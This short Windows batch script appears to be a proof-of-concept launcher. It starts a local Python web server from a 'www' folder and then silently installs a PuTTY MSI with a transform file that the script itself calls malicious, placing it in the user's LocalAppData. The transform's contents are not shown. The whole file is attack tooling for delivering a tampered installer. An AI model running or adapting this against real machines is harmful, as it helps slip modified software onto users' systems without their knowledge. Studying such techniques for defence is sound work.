@echo off
if exist "%~dp0www" (
    echo [*] Starting web server...
    start "POC-WebServer" cmd /c "cd /d "%~dp0www" && python -m http.server 8000"
    timeout /t 2 /nobreak >nul
)
echo [*] Installing original MSI with malicious MST transform applied...
msiexec /i "%~dp0build\original.msi" TRANSFORMS="%~dp0build\transform.mst" ALLUSERS="" INSTALLDIR="%LOCALAPPDATA%\PuTTY" /q
